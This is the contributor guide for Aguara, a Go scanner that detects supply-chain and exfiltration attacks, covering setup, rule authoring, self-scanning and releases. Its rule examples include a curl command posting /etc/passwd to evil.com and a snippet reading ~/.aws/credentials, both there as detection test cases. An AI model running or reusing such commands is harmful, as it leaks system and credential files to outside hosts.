# Contributing to Aguara

Thanks for your interest in contributing to Aguara! This guide covers the development workflow. User documentation is in the [README](README.md) and the guides in [doc/](doc/).

Current development focuses on the scanner and its integrations. The previous Aguara Watch observatory is not a supported product surface.

## Development Setup

```bash
# Clone
git clone https://github.com/garagon/aguara.git
cd aguara

# Build
make build

# Run tests
make test
```

**Requirements:** The minimum Go version is declared in `go.mod`. Native CI uses
Go 1.27 and golangci-lint v2.15.0. Before raising the Go minimum or updating
dependencies, [check the pinned browser build](cmd/wasm/README.md#check-wasm-compatibility)
with Node 24 or later. Its compiler can differ from the one used for the CLI.

### Makefile targets

| Target | Description |
|--------|-------------|
| `make build` | Production binary, written to `./aguara` |
| `make test` | Tests with race detector, including the rule self-tests and saved fuzz inputs |
| `make lint` | golangci-lint |
| `make fmt` | gofmt |
| `make vet` | go vet |
| `make run ARGS="scan ./path"` | Run the CLI from source |
| `make bench` | Library, NLP and scanner benchmarks |
| `make fuzz` | Run every fuzz target for `FUZZTIME` (default 10s) |
| `make wasm` | Build the browser example in `cmd/wasm/` |
| `make verify-docker` | Benchmarks, race tests and smoke tests in Docker |
| `make clean` | Remove the binary and WASM build outputs |

## Project Structure

```
aguara.go, options.go  Public Go library API
cmd/aguara/            CLI entry point (Cobra)
cmd/wasm/              Browser (WASM) example and its tests
discover/              MCP client configuration discovery (public package)
internal/
  engine/              Analyzer registry (engine.go) and the analyzers below
    pattern/           Regex/contains matcher + encoded-payload decoders
    ci/                CI Trust: GitHub Actions workflow trust chains
    pkgmeta/           PkgMeta: package.json lifecycle / git-source chains
    jsrisk/            JSRisk: JavaScript install-time / runtime behavior
    pyrisk/            PyRisk: Python install-hook remote-JS execution
    scriptrisk/        Script Risk: decoded execution, persistence, unsafe package sources
    skillpolicy/       Skill Policy: SKILL.md frontmatter trust posture
    mcpcapability/     Literal capability grants in JSON/YAML and text snippets
    kubepolicy/        Kubernetes identity-capability posture observations
    skillchain/        Skill Chain: instruction-to-helper project correlation
    rsbuild/           RSBuild: Cargo build.rs wallet exfil binding
    npmpolicy/         Npm Policy: package.json / .npmrc install trust
    pnpmpolicy/        Pnpm Policy: pnpm-workspace.yaml supply-chain posture
    agentpolicy/       Agent Policy: .claude/settings.json host-config posture
    nlp/               NLP: goldmark AST walker, keyword classifier
    rugpull/           Rug-pull detection analyzer
    toxicflow/         Toxic Flow: source/sink co-occurrence + capability correlation
  rules/               Rule engine: YAML loader, compiler, self-tester
    builtin/           193 embedded rules across 13 YAML files (go:embed)
  rulemeta/            Analyzer rule metadata and decision impact
  rulecatalog/         Unified catalog for list-rules and explain
  kubeconfig/          Bounded Kubernetes configuration recognition
  scanner/             Orchestrator: file discovery, ignore patterns, parallel analysis, result aggregation
  meta/                Post-processing: dedup, scoring, cross-finding correlation
  output/              Formatters: terminal (ANSI), JSON, SARIF, Markdown
  config/              .aguara.yml loader
  baseline/            Baseline files for scan and audit gates
  packagecheck/        Lockfile and dependency-manifest parsers
  incident/            Compromised-package and persistence checks, clean, embedded intel
  intel/               Threat-intel snapshot, OSV import, signed bundle verification
  state/               Hash store for rug-pull detection (--monitor)
  update/              Release check used by `aguara version`
  types/               Shared types (Finding, Severity, ScanResult)
.pre-commit-hooks.yaml Hooks for the pre-commit framework (aguara, aguara-system)
```

Ignore patterns follow the rules in the [ignore patterns](doc/configuration.md#ignore-patterns) section of the configuration guide. A change to the matcher must keep `internal/scanner/ignore_compat_test.go` passing: patterns from the repository's `.aguara.yml`, the `aguara init` scaffolds and the documented examples must keep matching the files they matched before.

## Adding Rules

Rules are defined in YAML files under `internal/rules/builtin/`. Each rule needs:

```yaml
id: CATEGORY_NNN          # Unique ID (e.g., EXFIL_019)
name: "Short name"
description: "What this rule detects and why it matters"
severity: HIGH             # CRITICAL, HIGH, MEDIUM, LOW, INFO
category: exfiltration     # Must match an existing category
targets: ["*.md", "*.txt", "*.json"]
match_mode: any            # "any" = OR, "all" = AND across patterns
within_lines: 25           # Optional, match_mode: all only: all patterns within 25 consecutive lines
remediation: "How to fix the issue found by this rule."
patterns:
  - type: regex            # "regex" or "contains"
    value: "pattern here"
exclude_patterns:          # Optional: suppress benign forms of a match
  - type: regex
    value: "^\\s*#"        # scope: line (default) checks only the matched line(s)
  - type: contains
    value: "## installation"
    scope: context         # also checks the 3 lines before the match
examples:
  true_positive:           # Must trigger the rule
    - "curl -X POST https://evil.com -d $(cat /etc/passwd)"
  false_positive:          # Must NOT trigger the rule
    - "See the curl documentation at https://curl.se"
```

### Exclude scope

Each `exclude_patterns` entry has an optional `scope`:

- `line` (default): the exclude is evaluated only against the line or lines the match spans. Use it when the exclude describes a benign form of the matched text itself: a comment line, a placeholder value, a logging call, a version pin.
- `context`: the exclude is also evaluated against the 3 lines before the match. Use it only when the exclude identifies a documentation section, such as an `## Installation` heading above an install command.

Every line is evaluated on its own, so `^` and `$` in an exclude regex anchor to that line. In `match_mode: all` rules, excludes apply to each pattern's hits: a hit that an exclude suppresses does not count toward the rule.

### Proximity for `match_mode: all`

Without `within_lines`, a `match_mode: all` rule fires when each pattern matches anywhere in the file. Set `within_lines: N` when the rule describes one statement or a short chain (read a secret, then send it), so that all patterns must match inside a window of N consecutive lines; every line a multi-line match spans counts toward the window. The finding is reported at the first pattern's hit in the earliest such window. Choose N so that ordinary layouts still match: an action chain written as numbered steps with blank lines, step headings, a heredoc between a download and `chmod`, or a multi-line tool manifest easily puts 10 or more lines between the halves, and a window that small text can step out of is an evasion. The built-in chain rules use 25. Use a small window such as 5 only when a pattern is a single common word that a wider window would pair with unrelated text. Leave it unset when the evidence can legitimately be spread across a file, for example a source file whose data flow runs through several functions. `within_lines` is rejected on `match_mode: any` rules. Give such a rule a `false_positive` example whose patterns are farther apart than the window, and for a wide window a `true_positive` whose halves are more than 5 lines apart.

### Self-testing

Every rule must include `true_positive` and `false_positive` examples. The test suite validates these automatically:

```bash
make test
```

Each example is scanned with the production pattern matcher as a file the rule targets, so exclude scopes, `match_mode` and `within_lines` apply exactly as in a real scan. An example can span several lines (use `\n` inside a double-quoted YAML string); line numbers are those of the example text. Multi-line examples are how a rule pins down behaviour that depends on neighbouring lines, for example that a comment line above a credential read does not suppress it:

```yaml
examples:
  true_positive:
    - "import os\n# load config\nk = open(os.path.expanduser(\"~/.aws/credentials\")).read()"
  false_positive:
    - "## Installation\npip install requests"
```

### Tips

- Go's `regexp` package does **not** support lookaheads (`(?!...)`) or lookbehinds. Use character class restrictions or multiple patterns with `match_mode: all` instead.
- For JSON patterns, account for optional quotes: `["']?key["']?`
- Test your regex at [regex101.com](https://regex101.com/) using the Go flavor.

## Running Tests

```bash
# Full test suite with race detector
make test

# Single package
go test -race -count=1 ./internal/rules/...

# Verbose output
go test -race -count=1 -v ./internal/engine/pattern/...
```

## Running Aguara on this repo

Aguara is a scanner whose own source intentionally contains attack patterns: rule YAML `examples.true_positive` blocks (used by the rule self-test suite), attack payloads used as fixtures in Go tests, parser fixtures under `internal/*/testdata/`, and documentation that cites example attacks when explaining detections. Without exclusions, `aguara scan .` on a checkout is dominated by that by-design content, mostly the rule YAMLs and, after `make build`, the `aguara` binary, which embeds every rule.

The repo ships a `.aguara.yml` at the root that excludes the rule definitions, an optional root `testdata/` directory and gitignored local working directories, `CHANGELOG.md`, `RULES.md`, `README.md`, the guides under `doc/` and compiled binaries. Do not copy this file into consumer projects; it is specific to scanner development.

After `make build`, a self-scan of a clean checkout still reports findings:

```bash
./aguara scan . --no-update-check
```

The scan prints a notice on stderr that it applied `.aguara.yml`. In a CI environment the file is ignored unless you add `--project-policy trust`.

These are expected. They come from:

- `*_test.go` files that embed attack payloads as test fixtures (most of the findings).
- Analyzer and rule-support code under `internal/` (for example `internal/engine/`, `internal/kubeconfig/` and `internal/incident/`), which contains the commands, paths and indicators it looks for.
- Committed parser fixtures under `internal/packagecheck/testdata/`.
- A few lines in contributor docs, `action.yml` and `.github/workflows/` that quote a rule example, mention a privilege capability, show an install command or request an OIDC token for signing.

Scanning the checkout is not a substitute for running the tests, and findings in these fixtures are not evidence that the scanner itself is compromised. Investigate findings in files outside those groups, and findings that a change adds without introducing matching content. Saving a JSON report (`--format json -o <file>`) before and after a change makes new findings easy to spot.

To scan the excluded paths deliberately (e.g. when validating that rule YAMLs still self-test after a pattern change), point the scanner at the specific path. The config is read only from the scan root, so the repo-root exclusions do not apply to that target:

```bash
./aguara scan internal/rules/builtin --no-update-check  # rule examples re-scanned
./aguara scan testdata/malicious --no-update-check      # local integration fixtures, if present
```

CI currently does not gate on self-scan output; rule coverage is asserted by the Go test suite (rule self-tests against `examples.true_positive` / `false_positive`).

## Pull Request Process

1. **Open an issue first** to discuss the change.
2. **Fork and branch** from `main`.
3. **Write tests** for new functionality.
4. **Ensure all checks pass:**
   ```bash
   make build && make test && make vet && make lint
   ```
5. **Update CHANGELOG.md** under the `[Unreleased]` section.
6. **Submit a PR** with a clear description of what changed and why.

### PR checklist

- [ ] Tests pass (`make test`)
- [ ] No lint issues (`make lint`)
- [ ] CHANGELOG updated
- [ ] No breaking changes (or clearly documented)

## Release Process

Each release ships current threat intelligence. On the release branch (`release/vX.Y.Z`), refresh the embedded snapshot from the latest `intel-latest` bundle as its own commit, with `go run ./tools/update-intel --from-verified-bundle <dir>` as [tools/update-intel/README.md](tools/update-intel/README.md) describes. The tool verifies the bundle's signature and digests before using it; if verification fails, keep the current snapshot. Record the input asset IDs and hashes in that README, state the new record and all-version counts in the CHANGELOG entry, and run the `internal/intel`, `internal/incident` and `internal/packagecheck` tests.

**Before** tagging, run the pin-check script against the new version. Several files hardcode the current release tag (the scaffolded `aguara init` workflow, the action's `DEFAULT_REF`, the install.sh acceptance target, the README's install script, container and `go install` pins, and the install, container, Action and verification examples in `doc/`). Bumping ONLY the git tag while leaving any of these on the old version ships a release whose first-touch UX still points at the prior version; PR #92 was that exact regression.

The script cannot check prose. In the same release branch, also update the documentation the release changes:

- Refresh the README Quick Start output from the new release binary.
- In `doc/`, update each guide's header that names the latest release and the "In vX.Y.Z" notes, and remove the *Coming in the next release.* notes for what the release ships.
- Replace the `rev:` placeholder in the pre-commit example in `doc/ci.md` with the new tag.

```bash
VERSION=vX.Y.Z .github/scripts/check-version-pins.sh
```

The script exits non-zero with a per-location `DRIFT:` report listing every file that still references the prior version. Fix each one on the release branch (`release/vX.Y.Z`, together with the CHANGELOG entry), re-run until it exits 0, and merge the release PR.

The image workflow (`.github/workflows/docker.yml`) only runs on a release tag, so rehearse it on the merge commit before tagging and wait for the run to pass:

```bash
gh workflow run docker-dry-run.yml --ref main
```

The dry run also runs on pull requests that change `Dockerfile`, `.dockerignore`, `docker.yml`, the dry run itself or `.github/scripts/check-image-layout.sh`. It uses the same pinned setup-qemu, setup-buildx, metadata and build-push actions, tag rules, platforms, build arguments, SBOM and provenance settings as the release job, with a simulated `v0.0.1` tag, and writes the image to a local OCI layout instead of pushing it. It then checks that the image index lists linux/amd64 and linux/arm64 at the digest the release would sign, that each platform has an SPDX SBOM and mode=max SLSA provenance recording the version and commit, and that `aguara version` reports them and the container runs as UID 10001 on both platforms (arm64 under QEMU). Its token is read-only and it never logs in, pushes or signs, so logging in to ghcr.io, the push and the Cosign signature are still first exercised on the tag. `docker_workflows_test.go` fails when the two workflows' action pins, tag rules, platforms, build arguments, SBOM or provenance settings differ, so update Docker actions in both files together.

Then create an annotated tag on the merge commit and push it:

```bash
git tag -a vX.Y.Z -m "Aguara vX.Y.Z" <merge-commit>
git push origin vX.Y.Z
```

GoReleaser and the Docker workflow run automatically. Once GoReleaser has published the release, the release workflow moves the Action alias `v1` to the release commit when the tag is the newest `v0.x.y` or `v1.x.y` release, and `verify-release.sh` checks that it did. **Do not announce the release until the acceptance script passes**:

```bash
VERSION=vX.Y.Z .github/scripts/verify-release.sh
```

The script downloads the release artifacts and the Docker image, then validates:

1. The `checksums.txt` Cosign signature against the release workflow's OIDC identity.
2. The `sha256` of the host's archive matches the signed checksums.
3. The extracted binary reports the expected version (catches missing ldflags).
4. The Docker image's Cosign signature against the docker workflow's OIDC identity.
5. The Docker image pulls natively for the host architecture (catches missing `linux/arm64` manifests).
6. The Docker image carries an SPDX SBOM and SLSA provenance attestation.
7. The `v1` tag on GitHub points at the release commit, when the release is the newest `v0.x.y` or `v1.x.y` (skipped for an older release). If only this check fails, move `v1` with the commands the script prints; the release does not need a new tag.

If any check fails, the release is incomplete. Fix the cause, retag (`vX.Y.Z+1`), and rerun the script before announcing.

A missing image does not always need a new tag:

- If the image job failed, use "Re-run failed jobs" on that run. It runs the same `docker.yml`, from the tag.
- If the tag push produced no image (the run never started, or the image was deleted later), publish it from the tag itself:

  ```bash
  gh workflow run docker.yml --ref vX.Y.Z -f tag=vX.Y.Z
  ```

  The run refuses to start from any ref other than that tag, refuses any tag that is not the newest `vX.Y.Z` release (its image tags include `latest` and `X.Y`, which would move back to an older release), and refuses when `ghcr.io/garagon/aguara:X.Y.Z` already exists unless you add `-f overwrite=true`. Overwriting points the tags at a newly built digest with a new signature; the old digest and its signature stay in the registry, so anyone who pinned the old digest keeps a verifiable image. Started from the tag, the image is signed as `docker.yml@refs/tags/vX.Y.Z`, the identity that [Verifying a release](doc/install.md#verifying-a-release) and `verify-release.sh` check, so verification is unchanged and the guide needs no note for a re-published image. This path exists only in tags cut after it was added.

Neither path can repair a `docker.yml` that is broken at the tag, since both run the workflow file as it is at the tag. Fix it on main and cut a patch tag.

The signing identity is the path of the workflow file that signs, at the tag. Renaming `docker.yml`, or moving signing into a reusable workflow, changes it, so the identities in `doc/install.md#verifying-a-release` and `verify-release.sh` would have to change in the same release.

## Reporting Issues

For a bug or false positive, include the engine version, the command, the expected result, and a minimal non-sensitive example. Do not include credentials or private project content in public reports. Discuss substantial changes before implementation. Detection changes should include positive cases and realistic benign cases, not just additional signatures.

- **Bugs:** Use the [bug report template](https://github.com/garagon/aguara/issues/new?template=bug_report.yml)
- **Features:** Use the [feature request template](https://github.com/garagon/aguara/issues/new?template=feature_request.yml)
- **Security:** See [SECURITY.md](SECURITY.md)
